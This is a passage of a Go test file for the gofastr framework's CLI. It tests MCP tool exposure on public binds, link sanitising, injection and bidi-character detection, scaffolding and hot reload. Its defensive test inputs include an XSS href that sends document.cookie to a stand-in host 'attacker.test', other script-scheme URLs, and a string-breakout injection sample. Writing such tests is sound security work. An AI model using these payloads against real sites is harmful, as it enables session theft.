	// Phase 2 (the finding): the same app on a non-loopback bind. The
	// withdrawn set is the whole dev-implied mutating/disclosing surface:
	// the entity writes, battery/log's set_level, the two disclosing log
	// reads, and the disk-writing contract tool.
	app, client, stop := startDevMCPApp(t, "0.0.0.0:0")
	defer stop()

	withdrawn := append(append([]string{}, mutating...),
		"log_recent", "log_filter", "contracts_fix")
	listed = client.listedTools(t)
	for _, name := range withdrawn {
		if listed[name] {
			t.Errorf("SECURITY: [exposure] anonymous tools/list on an exposed dev bind disclosed dev-implied mutating tool %q", name)
		}
	}

	// Reach proof: log_set_level registers directly on the MCP server (its
	// own doc: "no route middleware ever runs for it") and its gate is nil
	// under the dev implication — so this call must NOT succeed on an
	// exposed bind. It answers with .previous_level on success.
	res := client.call(t, 2, "tools/call", `{"name":"log_set_level","arguments":{"level":"ERROR"}}`)
	if res.Error == nil {
		blob, _ := json.Marshal(res.Result)
		t.Errorf("SECURITY: [exposure] anonymous tools/call log_set_level succeeded on an exposed dev bind (went quiet for the attacker): %s", blob)
	}
	if n := devMCPNotesCount(t, app); n != 0 {
		t.Errorf("SECURITY: [exposure] anonymous tools/call notes_create on an exposed dev bind inserted a row (count=%d)", n)
	}
}

func TestAppSpecTypedBlockHelpersAreByteIdentical(t *testing.T) {
	t.Parallel()
	for _, class := range []string{"", "lead"} {
		var attrs map[string]string
		if class != "" {
			attrs = map[string]string{"class": class}
		}
		if a, b := string(render.Tag("p", attrs, render.Text("hi"))), string(html.Paragraph(html.TextConfig{Class: class}, render.Text("hi"))); a != b {
			t.Errorf("p class=%q: %q != %q", class, a, b)
		}
		if a, b := string(render.Tag("div", attrs, render.Text("hi"))), string(html.Div(html.DivConfig{Class: class}, render.Text("hi"))); a != b {
			t.Errorf("div class=%q: %q != %q", class, a, b)
		}
	}
}

func TestUILinkNeutralizesBadScheme(t *testing.T) {
	t.Parallel()
	for _, href := range []string{"javascript:fetch('//attacker.test/'+document.cookie)", "JavaScript:PWN()", "java\tscript:PWN()", "data:text/html,<script>1</script>", "vbscript:PWN()"} {
		low := strings.ToLower(string(ui.Link(ui.LinkConfig{Href: href, Text: "Create an account"})))
		for _, bad := range []string{"javascript:", "vbscript:", "data:text/html"} {
			if strings.Contains(low, bad) {
				t.Errorf("SECURITY: ui.Link rendered %q: %s", href, low)
			}
		}
	}
	if !strings.Contains(string(ui.Link(ui.LinkConfig{Href: "/register", Text: "Create an account"})), `href="/register"`) {
		t.Error("ui.Link dropped safe relative href")
	}
}

func TestAuditOracleDetectsSyntheticInjection(t *testing.T) {
	t.Parallel()
	if injected, err := clitest.AuditInjectedIdent("bad.go", "package main\n\nvar s = `x` + PWNX() + `y`\n"); err != nil || !injected {
		t.Fatalf("bad.go: injected=%v err=%v", injected, err)
	}
	if injected, _ := clitest.AuditInjectedIdent("bad2.go", "package main\n\nvar s = \"x\" + PWNX() + \"y\"\n"); !injected {
		t.Fatal("interpreted-string breakout not flagged")
	}
	if injected, err := clitest.AuditInjectedIdent("good.go", "package main\n\nvar s = \"x`+PWNX()+`y\"\n"); err != nil || injected {
		t.Fatalf("good.go: injected=%v err=%v", injected, err)
	}
}

func TestGenerateScreenInInitBuilds(t *testing.T) {
	clitest.VariantBuild(t, "cmd/gofastr/internal/initcmd/", "cmd/gofastr/internal/appgen/")
	for _, name := range []string{"with-entity", "without-entity"} {
		t.Run(name, func(t *testing.T) {
			parent := t.TempDir()
			clitest.CovT_chdir(t, parent)
			args := []string{"starter"}
			if name == "without-entity" {
				args = append(args, "--no-entity")
			}
			clitest.CovT_capStdout(t, func() { initcmd.RunInit(args) })
			dir := filepath.Join(parent, "starter")
			clitest.CovT_chdir(t, dir)
			clitest.WriteAddGoMod(t, dir, "local/starter")
			out := clitest.CovT_capStdout(t, func() { generatecmd.RunGenerate([]string{"screen", "about"}) })
			if !strings.Contains(out, "Registered") || !strings.Contains(clitest.ReadFile(t, dir, "main.go"), `site.Register("/about", &AboutScreen{}, nil)`) {
				t.Fatalf("screen not registered: %s", out)
			}
			clitest.BuildGenerated(t, dir)
		})
	}
}

func TestInitMainFailsClosedOnMigrationError(t *testing.T) {
	t.Parallel()
	work := t.TempDir()
	cmd := exec.Command(BuildGofastrBin(t), "init", "migrfail", "--module=example.com/migrfail")
	cmd.Dir = work
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("gofastr init: %v\n%s", err, out)
	}
	src, err := os.ReadFile(filepath.Join(work, "migrfail", "main.go"))
	if err != nil {
		t.Fatal(err)
	}
	mainSrc := string(src)
	if strings.Contains(mainSrc, "Migration warning") {
		t.Fatalf("generated main.go warns and boots on migration error")
	}
	for _, want := range []string{"framework.WithMigrations(entities.RegisterMigrations)", "framework.MainFunc(buildApp)", "return fwApp, addr, nil"} {
		if !strings.Contains(mainSrc, want) {
			t.Fatalf("main.go missing %q", want)
		}
	}
}

func assertScaffoldFilesExist(t *testing.T, dir string) {
	t.Helper()
	for _, file := range []string{"main.go", "screens.go", "entities/entities.go", "migrations/.gitkeep", ".env", ".gitignore", ".git", "go.mod"} {
		if _, err := os.Stat(filepath.Join(dir, file)); err != nil {
			t.Errorf("missing %s: %v", file, err)
		}
	}
}

func TestInitFreshDirectory(t *testing.T) {
	bin, work := BuildGofastrBin(t), t.TempDir()
	t.Setenv("GOTOOLCHAIN", "local")
	for i := range 3 {
		name := fmt.Sprintf("repro-check-%d", i)
		cmd := exec.Command(bin, "init", name, "--module=local/"+name)
		cmd.Dir = work
		out, err := cmd.CombinedOutput()
		if err != nil || strings.Count(string(out), "Created project "+name) != 1 || strings.Contains(string(out), "already exists") {
			t.Fatalf("fresh init %d: %v\n%s", i, err, out)
		}
		assertScaffoldFilesExist(t, filepath.Join(work, name))
	}
	sentinel, envPath := filepath.Join(work, "repro-check-0", "main.go"), filepath.Join(work, "repro-check-0", ".env")
	envBefore, err := os.ReadFile(envPath)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(sentinel, []byte("keep this file\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(bin, "init", "repro-check-0")
	cmd.Dir = work
	out, err := cmd.CombinedOutput()
	if exit, ok := err.(*exec.ExitError); !ok || exit.ExitCode() != 1 || !strings.Contains(string(out), "already exists") || !strings.Contains(string(out), "This invocation has not written any files") || strings.Contains(string(out), "run 'gofastr init .'") {
		t.Fatalf("repeat init: %v\n%s", err, out)
	}
	if got, err := os.ReadFile(sentinel); err != nil || string(got) != "keep this file\n" {
		t.Fatalf("sentinel modified: %q %v", got, err)
	}
	if got, err := os.ReadFile(envPath); err != nil || string(got) != string(envBefore) {
		t.Fatalf(".env modified: %v", err)
	}
}

func TestInitDropsAIAgentFiles(t *testing.T) {
	t.Parallel()
	work := t.TempDir()
	cmd := exec.Command(BuildGofastrBin(t), "init", "smoke", "--no-entity")
	cmd.Dir = work
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("gofastr init: %v\n%s", err, out)
	}
	for _, rel := range []string{"smoke/AGENTS.md", "smoke/CLAUDE.md", "smoke/.claude/skills/gofastr-host/SKILL.md"} {
		if _, err := os.Stat(filepath.Join(work, rel)); err != nil {
			t.Errorf("missing %s", rel)
		}
	}
	for _, rel := range []string{"smoke/DESIGN.md", "smoke/.agents"} {
		if _, err := os.Lstat(filepath.Join(work, rel)); err == nil {
			t.Errorf("unexpected %s", rel)
		}
	}
	if body, _ := os.ReadFile(filepath.Join(work, "smoke", "AGENTS.md")); !strings.Contains(string(body), "| Need | Use | Docs |") {
		t.Error("AGENTS.md missing battery table")
	}
}

func TestNewNoArgsExitsNonZero(t *testing.T) {
	t.Parallel()
	out, err := exec.Command(BuildGofastrBin(t), "new").CombinedOutput()
	if err == nil || !strings.Contains(strings.ToLower(string(out)), "usage") {
		t.Fatalf("new: err=%v out=%s", err, out)
	}
}

func TestNewHelpExitsZero(t *testing.T) {
	t.Parallel()
	out, err := exec.Command(BuildGofastrBin(t), "new", "-h").CombinedOutput()
	low := strings.ToLower(string(out))
	if err != nil || (!strings.Contains(low, "usage") && !strings.Contains(low, "resources")) {
		t.Fatalf("new -h: err=%v out=%s", err, out)
	}
}

func TestNewCLIGeneratedHandlerBuilds(t *testing.T) {
	bin, dir := BuildGofastrBin(t), t.TempDir()
	clitest.WriteTestFile(t, filepath.Join(dir, "main.go"), "package main\n\nfunc main() {}\n")
	cmd := exec.Command(bin, "new", "handler", "Ping", "--method", "GET", "--path", "/ping")
	cmd.Dir = dir
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("new handler: %v\n%s", err, out)
	}
	if _, err := os.Stat(filepath.Join(dir, "ping_handler.go")); err != nil {
		t.Fatalf("handler not scaffolded: %v", err)
	}
	ent := exec.Command(bin, "new", "entity", "User", "name:string")
	ent.Dir = dir
	if out, err := ent.CombinedOutput(); err == nil || !strings.Contains(string(out), "removed") {
		t.Fatalf("new entity should fail with removed: err=%v out=%s", err, out)
	}
}

func TestValidateCmdValidExitsZero(t *testing.T) {
	path := filepath.Join(t.TempDir(), "gofastr.yml")
	clitest.WriteFileAll(t, path, "app:\n  name: Demo\nentities:\n  - name: users\n    fields:\n      - name: username\n        type: string\n  - name: posts\n    fields:\n      - name: title\n        type: string\n      - name: author_id\n        type: relation\n        to: users\n")
	var code int
	out := clitest.CovT_capStdout(t, func() { code = clitest.CovT_capExit(t, func() { dispatch([]string{"validate", path}) }) })
	if code != -1 || !strings.Contains(out, "valid") {
		t.Fatalf("validate: code=%d out=%s", code, out)
	}
}

func TestValidateCmdBadRelationExits1(t *testing.T) {
	path := filepath.Join(t.TempDir(), "gofastr.yml")
	clitest.WriteFileAll(t, path, "entities:\n  - name: posts\n    fields:\n      - name: author_id\n        type: relation\n        to: users\n")
	var code int
	out := clitest.CovT_capOutput(t, func() { code = clitest.CovT_capExit(t, func() { dispatch([]string{"validate", path}) }) })
	if code != 1 {
		t.Fatalf("want exit 1, got %d\n%s", code, out)
	}
	for _, want := range []string{path, "author_id", `"users"`, "declare"} {
		if !strings.Contains(out, want) {
			t.Fatalf("missing %q in %s", want, out)
		}
	}
}

func checkGeneratedFileMarker(t *testing.T, rel string, marked map[string]codegen.Marker) (isGen bool) {
	t.Helper()
	m, ok := marked[filepath.ToSlash(rel)]
	if !ok {
		t.Errorf("%s has no marker", rel)
		return false
	}
	if strings.HasSuffix(rel, ".gen.go") {
		if m.Kind != codegen.KindDerived || m.Generator != "styles" {
			t.Errorf("%s marker = %#v", rel, m)
		}
		return true
	}
	if m.Kind != codegen.KindScaffold || m.Generator != "app" || m.Version != appgen.MarkerVersion(project.CliVersion()) {
		t.Errorf("%s marker = %#v", rel, m)
	}
	return false
}

func TestGeneratedAppFilesAreMarked(t *testing.T) {
	dir := t.TempDir()
	clitest.CovT_chdir(t, dir)
	bp := filepath.Join(dir, "bp.yml")
	if err := os.WriteFile(bp, []byte(clitest.ChromeAppSpecYAML()), 0o600); err != nil {
		t.Fatal(err)
	}
	clitest.CovT_capStdout(t, func() { generatecmd.RunGenerate([]string{"app", bp}) })
	entries, err := verifycmd.ScanProvenance(dir)
	if err != nil {
		t.Fatal(err)
	}
	marked := map[string]codegen.Marker{}
	for _, e := range entries {
		if e.Edited {
			t.Errorf("%s reads as edited", e.Path)
		}
		marked[e.Path] = e.Marker
	}
	goFiles, genFiles := 0, 0
	if err := filepath.WalkDir(dir, func(p string, d os.DirEntry, err error) error {
		if err != nil || d.IsDir() || !strings.HasSuffix(p, ".go") {
			return err
		}
		goFiles++
		rel, _ := filepath.Rel(dir, p)
		if checkGeneratedFileMarker(t, rel, marked) {
			genFiles++
		}
		return nil
	}); err != nil {
		t.Fatal(err)
	}
	if goFiles == 0 || genFiles == 0 {
		t.Fatalf("goFiles=%d genFiles=%d", goFiles, genFiles)
	}
}

func TestDevMCPKeepsStdoutForTheProtocol(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	clitest.WriteTestFile(t, filepath.Join(dir, "go.mod"), "module app\n\ngo 1.27\n\nrequire github.com/DonaldMurillo/gofastr v0.1.0\n")
	app := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, `{"jsonrpc":"2.0","id":1,"result":{"tools":[{"name":"","inputSchema":{"type":"object"}}]}}`)
	}))
	defer app.Close()
	record, err := devstate.NewRecorder(dir, strings.TrimPrefix(app.URL, "http://"))
	if err != nil {
		t.Fatal(err)
	}
	defer record.Close()
	record.Started(1)
	cmd := exec.Command(BuildGofastrBin(t), "dev", "mcp", "--dir", dir)
	cmd.Stdin = strings.NewReader(`{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"t","version":"1"}}}` + "\n" +
		`{"jsonrpc":"2.0","method":"notifications/initialized"}` + "\n" +
		`{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"dev_status","arguments":{}}}` + "\n")
	var stderr bytes.Buffer
	cmd.Stderr = &stderr
	out, err := cmd.Output()
	if err != nil || !strings.Contains(stderr.String(), "left out") {
		t.Fatalf("dev mcp: err=%v stderr=%q", err, stderr.String())
	}
	lines := strings.Split(strings.TrimSpace(string(out)), "\n")
	if len(lines) != 2 || !strings.Contains(lines[0], "after_build") {
		t.Fatalf("stdout = %q", out)
	}
	for _, line := range lines {
		var msg struct{ Result map[string]any }
		if err := json.Unmarshal([]byte(line), &msg); err != nil || msg.Result == nil {
			t.Errorf("bad JSON-RPC: %q (%v)", line, err)
		}
	}
}

func TestCITypeScriptIsPinned(t *testing.T) {
	t.Parallel()
	var wf struct {
		Jobs map[string]struct {
			Env   map[string]string `yaml:"env"`
			Steps []struct {
				Run string `yaml:"run"`
			} `yaml:"steps"`
		} `yaml:"jobs"`
	}
	if err := yaml.Unmarshal([]byte(workflowSource(t, "ci.yml")), &wf); err != nil {
		t.Fatalf("parse ci.yml: %v", err)
	}
	job, ok := wf.Jobs["test-shards"]
	if !ok || job.Env["GOFASTR_REQUIRE_TSC"] != "1" {
		t.Fatalf("test-shards job missing GOFASTR_REQUIRE_TSC=1")
	}
	version := job.Env["GOFASTR_TSC_VERSION"]
	if !regexp.MustCompile(`^[0-9]+\.[0-9]+\.[0-9]+$`).MatchString(version) {
		t.Errorf("GOFASTR_TSC_VERSION = %q", version)
	}
	installs := 0
	for _, s := range job.Steps {
		if strings.Contains(s.Run, "typescript") {
			installs++
			if !strings.Contains(s.Run, `npm install -g "typescript@${GOFASTR_TSC_VERSION}"`) && !strings.Contains(s.Run, "npm install -g typescript@"+version+" ") {
				t.Errorf("ts install mismatch: %q", s.Run)
			}
		}
	}
	if installs != 1 {
		t.Errorf("installs = %d", installs)
	}
}

const pgSwitchSpec = `app:
  name: PgSwitch
  module: github.com/DonaldMurillo/gofastr/examples/pgswitch
  db:
    driver: postgres
entities:
  - name: widgets
    crud: true
    fields:
      - name: title
        type: string
        required: true
screens:
  - name: home
    route: /
    body:
      - kind: entity_list
        entity: widgets
        fields: [title]
`

func TestPostgresSpecAppBootsOnSQLite(t *testing.T) {
	if testing.Short() {
		t.Skip("generates, builds, and boots an app")
	}
	clitest.VariantBuild(t, "cmd/gofastr/internal/appgen/")
	fixture := filepath.Join(t.TempDir(), "gofastr.yml")
	if err := os.WriteFile(fixture, []byte(pgSwitchSpec), 0o600); err != nil {
		t.Fatal(err)
	}
	bin, appDir := exampleTree(t, fixture, "pgswitch")
	t.Setenv("DB_DRIVER", "sqlite")
	baseURL, output, _ := bootGeneratedApp(t, "pgswitch", bin, appDir)
	if strings.Contains(output.String(), "unknown driver") {
		t.Fatalf("unknown driver:\n%s", output.String())
	}
	resp, err := bootProbeClient.Get(baseURL + "/")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode >= 500 {
		t.Fatalf("status %d:\n%s", resp.StatusCode, output.String())
	}
}

var hostileRunes = []struct {
	name string
	r    rune
}{{"RLO U+202E", '\u202E'}, {"LRI U+2066", '\u2066'}, {"CSI-8bit U+009B", '\u009B'}, {"OSC-8bit U+009D", '\u009D'}, {"ZWSP U+200B", '\u200B'}, {"BOM U+FEFF", '\uFEFF'}}

const verifyHostileLine = "const es = new EventSource(\"/x\u202Erevo\u2066\u009Bcmd\u009D\u200Bhidden\uFEFF\"); // stream"

func assertNoHostile(t *testing.T, label, out string) {
	t.Helper()
	for _, h := range hostileRunes {
		if strings.ContainsRune(out, h.r) {
			t.Errorf("SECURITY: %s carries %s", label, h.name)
		}
	}
}

func TestVerifyReportScrubBidiAndC1(t *testing.T) {
	dir := clitest.WriteModule(t, map[string]string{"stream.go": "package main\n\nconst js = `" + verifyHostileLine + "`\n"})
	out, _ := captureVerify(t, []string{"--root", dir, "--no-vet"})
	if !strings.Contains(out, "EventSource") || strings.ContainsRune(out, 0x1b) {
		t.Fatalf("verify report check failed:\n%s", out)
	}
	assertNoHostile(t, "verify report", out)
	rule, ok := contracts.LookupRule(contracts.RuleBespokeEventSource)
	if !ok {
		t.Fatal("rule missing")
	}
	report := &contracts.Report{FailOn: contracts.SeverityWarn, Diagnostics: []contracts.Diagnostic{{
		RuleID: rule.ID, Slug: rule.Slug, File: "ev\u202Eil.js", Line: 1,
		Message: "bespoke EventSource: matched `new EventSource(\x1b[31m\u009B\u202E)`" + verifyHostileLine,
	}}}
	summary := devcmd.NewDevContractWatch(".").Summarise(report)
	if !strings.Contains(summary, "EventSource") || strings.ContainsRune(summary, 0x1b) {
		t.Fatalf("dev summary check failed:\n%s", summary)
	}
	assertNoHostile(t, "dev-loop summary", summary)
}

type devHarness struct {
	t          *testing.T
	bin        string
	dir        string
	port       string
	cmd        *exec.Cmd
	cancelFunc context.CancelFunc
	output     clitest.SyncBuffer
}

func newDevHarness(t *testing.T) *devHarness {
	t.Helper()
	bin := clitest.BuildGofastrBinary(t)
	dir := t.TempDir()

	initCmd := exec.Command(bin, "init", "hotreload", "--no-entity")
	initCmd.Dir = dir
	if out, err := initCmd.CombinedOutput(); err != nil {
		t.Fatalf("gofastr init: %v\n%s", err, out)
	}

	projDir := filepath.Join(dir, "hotreload")
	repoRoot, err := filepath.Abs(filepath.Join("..", ".."))
	if err != nil {
		t.Fatal(err)
	}
	replaceCmd := exec.Command("go", "mod", "edit", "-replace", "github.com/DonaldMurillo/gofastr="+repoRoot)
	replaceCmd.Dir = projDir
	if out, err := replaceCmd.CombinedOutput(); err != nil {
		t.Fatalf("go mod edit -replace: %v\n%s", err, out)
	}
	tidyCmd := exec.Command("go", "mod", "tidy")
	tidyCmd.Dir = projDir
	if out, err := tidyCmd.CombinedOutput(); err != nil {
		t.Fatalf("go mod tidy: %v\n%s", err, out)
	}

	return &devHarness{t: t, bin: bin, dir: projDir, port: clitest.NextE2EPort(t)}
}

func (h *devHarness) start() {
	h.t.Helper()
	ctx, cancel := context.WithCancel(context.Background())
	h.cancelFunc = cancel

	cmd := exec.CommandContext(ctx, h.bin, "dev", "-p", h.port, "--dir", h.dir)
	// GOFASTR_ISOLATION=off: the child app resolves worktree isolation from
	// its cwd, so running this suite from a linked git worktree would
	// silently remap the port the test polls.
	cmd.Env = append(append(os.Environ(), clitest.DevTempEnv(h.t)...), "PORT=localhost:"+h.port, "GOFASTR_ISOLATION=off")
	cmd.Stdout = &h.output
	cmd.Stderr = &h.output
	// Set process group so we can kill the entire tree (gofastr dev + child server).
	// Without this, SIGKILL on gofastr dev leaves the child server as an orphan.
	clitest.ConfigureTestProcessGroup(cmd)
	h.cmd = cmd

	if err := cmd.Start(); err != nil {
		h.t.Fatalf("start gofastr dev: %v", err)
	}
	h.t.Cleanup(watchProcessTree(cmd, cancel))

	h.waitForServer(60 * time.Second)
}

func (h *devHarness) waitForServer(timeout time.Duration) {
	h.t.Helper()
	url := fmt.Sprintf("http://localhost:%s/", h.port)
	deadline := time.Now().Add(timeout)
	for time.Now().Before(deadline) {
		resp, err := http.Get(url)
		if err == nil {
			resp.Body.Close()
			if resp.StatusCode == 200 {
				return
			}
		}
		time.Sleep(200 * time.Millisecond)
	}
	h.t.Fatalf("server on :%s did not respond within %v.\nOutput:\n%s", h.port, timeout, h.output.String())
}

func (h *devHarness) modifyHomeScreen(newTitle string) {
	h.t.Helper()
	homeGo := filepath.Join(h.dir, "screens.go")
	data, err := os.ReadFile(homeGo)
	if err != nil {
		h.t.Fatalf("read home.go: %v", err)
	}
	replaced := strings.ReplaceAll(string(data), "hotreload", newTitle)
	if replaced == string(data) {
		h.t.Fatal("modifyHomeScreen: replacement had no effect")
	}
	if err := os.WriteFile(homeGo, []byte(replaced), 0o644); err != nil {
		h.t.Fatalf("write home.go: %v", err)
	}
}

func (h *devHarness) baseURL() string {
	return fmt.Sprintf("http://localhost:%s/", h.port)
}

func fetchBody(t *testing.T, url string) string {
	t.Helper()
	resp, err := http.Get(url)
	if err != nil {
		t.Fatalf("GET %s: %v", url, err)
	}
	defer resp.Body.Close()
	if resp.StatusCode != 200 {
		t.Fatalf("GET %s: status %d", url, resp.StatusCode)
	}
	b, err := io.ReadAll(resp.Body)
	if err != nil {
		t.Fatalf("read body: %v", err)
	}
	return string(b)
}

func readAll(resp *http.Response) (string, error) {
	defer resp.Body.Close()
	b, err := io.ReadAll(resp.Body)
	return string(b), err
}

func shouldSkip(t *testing.T) {
	t.Helper()
	if testing.Short() {
		t.Skip("e2e: -short")
	}
	if os.Getenv("GOFASTR_DEV") == "1" {
		t.Skip("cannot run gofastr dev inside gofastr dev")
	}
}

// ─── E2E Tests ─────────────────────────────────────────────────────────

// TestE2E_HotReload_GoFileChange proves the full cycle:
//  1. `gofastr dev` starts and serves the initial page
//  2. Modifying a .go file triggers a rebuild
//  3. Server restarts and serves updated content
func TestE2E_HotReload_GoFileChange(t *testing.T) {
	t.Parallel()
	shouldSkip(t)

	h := newDevHarness(t)
	h.start()
	base := h.baseURL()

	// Phase 1: initial content.
	body := fetchBody(t, base)
	if !strings.Contains(body, "hotreload") {
		t.Fatalf("initial page missing 'hotreload': %s", clitest.Truncate(body, 500))
	}
	if !strings.Contains(body, "/__livereload.js") {
		t.Fatal("livereload script not injected — GOFASTR_DEV=1 not wired")
	}

	// Phase 2: modify.
	h.modifyHomeScreen("RELOADED_TITLE")

	// Phase 3: poll until updated content appears.
	deadline := time.Now().Add(60 * time.Second)
	for time.Now().Before(deadline) {
		resp, err := http.Get(base)
		if err == nil && resp.StatusCode == 200 {
			buf, _ := readAll(resp)
			if strings.Contains(buf, "RELOADED_TITLE") {
				return // success
			}
		} else if err == nil {
			_ = resp.Body.Close()
		}
		time.Sleep(500 * time.Millisecond)
	}
	t.Fatalf("server never served 'RELOADED_TITLE' after 60s.\nOutput:\n%s", h.output.String())
}

// TestE2E_HotReload_ServerStartsQuickly proves the dev server responds
// within a reasonable time after startup.
func TestE2E_HotReload_ServerStartsQuickly(t *testing.T) {
	t.Parallel()
	shouldSkip(t)

	h := newDevHarness(t)
	start := time.Now()
	h.start()
	elapsed := time.Since(start)

	if elapsed > 45*time.Second {
		t.Fatalf("server took %v to start — too slow", elapsed)
	}
	t.Logf("server started in %v", elapsed)
}

// TestE2E_HotReload_LivereloadEndpointSSE proves /__livereload SSE
// emits a ready event.
func TestE2E_HotReload_LivereloadEndpointSSE(t *testing.T) {
	t.Parallel()
	shouldSkip(t)

	h := newDevHarness(t)
	h.start()

	url := fmt.Sprintf("http://localhost:%s/__livereload", h.port)
	client := http.Client{Timeout: 5 * time.Second}
	resp, err := client.Get(url)
	if err != nil {
		t.Fatalf("GET /__livereload: %v", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != 200 {
		t.Fatalf("/__livereload status = %d, want 200", resp.StatusCode)
	}
	ct := resp.Header.Get("Content-Type")
	if !strings.Contains(ct, "text/event-stream") {
		t.Fatalf("Content-Type = %q, want text/event-stream", ct)
	}

	buf := make([]byte, 512)
	n, _ := resp.Body.Read(buf)
	body := string(buf[:n])
	if !strings.Contains(body, "event: ready") {
		t.Fatalf("SSE body missing 'event: ready':\n%s", body)
	}
}

// TestE2E_HotReload_LivereloadScriptServed proves /__livereload.js
// is served with correct content type and no-store caching.
func TestE2E_HotReload_LivereloadScriptServed(t *testing.T) {
	t.Parallel()
	shouldSkip(t)

	h := newDevHarness(t)
	h.start()

	url := fmt.Sprintf("http://localhost:%s/__livereload.js", h.port)
	resp, err := http.Get(url)
	if err != nil {
		t.Fatalf("GET /__livereload.js: %v", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != 200 {
		t.Fatalf("/__livereload.js status = %d, want 200", resp.StatusCode)
	}
	if ct := resp.Header.Get("Content-Type"); !strings.Contains(ct, "javascript") {
		t.Fatalf("Content-Type = %q, want application/javascript", ct)
	}
	if cc := resp.Header.Get("Cache-Control"); !strings.Contains(cc, "no-store") {
		t.Fatalf("Cache-Control = %q, want no-store", cc)
	}
}

// TestE2E_HotReload_BrowserAutoRefreshes runs the whole loop in a browser: an
// edit, a build that breaks and its fix all reach one open tab, which keeps
// its document the whole time.
func TestE2E_HotReload_BrowserAutoRefreshes(t *testing.T) {
	t.Parallel()
	shouldSkip(t)

	h := newDevHarness(t)
	h.start()

	ctx := chromedptest.Context(t, chromedptest.WindowSize(1280, 800), chromedptest.Timeout(150*time.Second))
	wait := func(expr string) {
		t.Helper()
		deadline := time.Now().Add(45 * time.Second)
		for {
			var ok bool
			err := chromedp.Do(ctx, chromedptest.EvalInto(`!!(`+expr+`)`, &ok))
			if ok && err == nil {
				return
			}
			if time.Now().After(deadline) {
				var state string
				_ = chromedp.Do(ctx, chromedptest.EvalInto(`JSON.stringify({kept: window.__kept, reason: window.__gofastrLiveReload?.reason, h1: document.querySelector('h1')?.textContent})`, &state))
				t.Fatalf("waiting for %s: %v\npage: %s\nDev output:\n%s", expr, err, state, h.output.String())
			}
			time.Sleep(100 * time.Millisecond)
		}
	}

	if err := chromedp.Do(ctx, chromedp.Navigate(h.baseURL())); err != nil {
		t.Fatalf("initial load: %v", err)
	}
	wait(`window.__gofastrLiveReload?.ready && document.querySelector('h1').textContent.toLowerCase().includes('hotreload')`)
	if err := chromedp.Do(ctx, chromedp.Evaluate[chromedp.Void](`window.__kept = true`)); err != nil {
		t.Fatal(err)
	}

	h.modifyHomeScreen("RELOADED_TITLE")
	wait(`window.__kept && document.querySelector('h1').textContent.includes('RELOADED_TITLE')`)

	screens := filepath.Join(h.dir, "screens.go")
	good, err := os.ReadFile(screens)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(screens, append(good, "\nvar broken int = undefinedName\n"...), 0o644); err != nil {
		t.Fatal(err)
	}
	wait(`window.__kept && document.querySelector('fui-dev-failure')?.shadowRoot.textContent.includes('undefinedName')`)

	if err := os.WriteFile(screens, []byte(strings.ReplaceAll(string(good), "RELOADED_TITLE", "FIXED_TITLE")), 0o644); err != nil {
		t.Fatal(err)
	}
	wait(`window.__kept && !document.querySelector('fui-dev-failure') && document.querySelector('h1').textContent.includes('FIXED_TITLE')`)
}

// evalScenario groups a "scaffold then query" integration test.
// Each scenario creates a temp project via `gofastr init`, then
// runs `gofastr docs` commands that an AI agent would run when
// asked about planning a site.
type evalScenario struct {
	name string
	// initArgs are passed to `gofastr init` (name is always "evalapp").
	initArgs []string
	// queries run after scaffolding. Each query is a (subcommand, args)
	// pair against the gofastr binary.
	queries []evalQuery
	// assertions check the combined output of all queries.
	assertions []evalAssertion
}

type evalQuery struct {
	desc string
	args []string // e.g. []string{"docs", "--grep", "auth"}
}

type evalAssertion struct {
	desc  string
	check func(t *testing.T, outputs []string)
}

// TestEvalNewUserPlansSite simulates a fresh user who:
//  1. Runs `gofastr init my-blog`
//  2. Asks "I want to build a blog with auth, what features does the framework have?"
//
// The eval verifies the docs pipeline surfaces the right answers.
func TestEvalNewUserPlansSite(t *testing.T) {
	t.Parallel()
	bin := BuildGofastrBin(t)
	work := t.TempDir()

	// Step 1: scaffold
	initCmd := exec.Command(bin, "init", "my-blog", "--module=example.com/myblog")
	initCmd.Dir = work
	if out, err := initCmd.CombinedOutput(); err != nil {
		t.Fatalf("gofastr init: %v\n%s", err, out)
	}
	project := filepath.Join(work, "my-blog")

	// Step 2: verify onboarding files exist (what an agent sees first);
	// .git/HEAD means git init ran.
	t.Run("onboarding_files_present", func(t *testing.T) {
		requireFiles(t, project, "CLAUDE.md", "AGENTS.md", ".claude/skills/gofastr-host/SKILL.md", ".gitignore", ".git/HEAD")
	})

	// Step 3: CLAUDE.md imports AGENTS.md, which surfaces the docs (an
	// agent reads this first).
	t.Run("claude_md_points_to_docs", func(t *testing.T) {
		requireClaudeImportsAgents(t, project)
		requireContains(t, "AGENTS.md", readProjectFile(t, project, "AGENTS.md"),
			"gofastr docs --grep", "backend-capability-map", "ui-capability-map", "battery/auth")
	})

	// Step 4: simulate "I need auth for my blog" → search docs
	t.Run("docs_search_auth", func(t *testing.T) {
		body := strings.ToLower(runGofastr(t, bin, "docs", "--grep", "auth"))
		requireContains(t, "docs grep 'auth'", body, "auth", "session")
	})

	// Step 5: simulate "show me the auth docs" → read a topic
	t.Run("docs_read_auth", func(t *testing.T) {
		requireContains(t, "auth doc", runGofastr(t, bin, "docs", "auth"), "battery/auth", "EntityUserStore", "SessionMiddleware")
	})

	// Step 6: simulate "I need an admin panel" → search + read
	t.Run("docs_search_admin", func(t *testing.T) {
		requireContains(t, "admin doc", runGofastr(t, bin, "docs", "admin"), "battery/admin")
	})

	// Step 7: simulate "how do I style my pages?" → UI docs
	t.Run("docs_search_ui", func(t *testing.T) {
		body := runGofastr(t, bin, "docs", "--grep", "StyleSheet theme")
		if !containsAny(body, "ui-getting-started", "ui-new-components", "theme") {
			t.Errorf("docs grep 'StyleSheet theme' found no UI topics:\n%s", body)
		}
	})

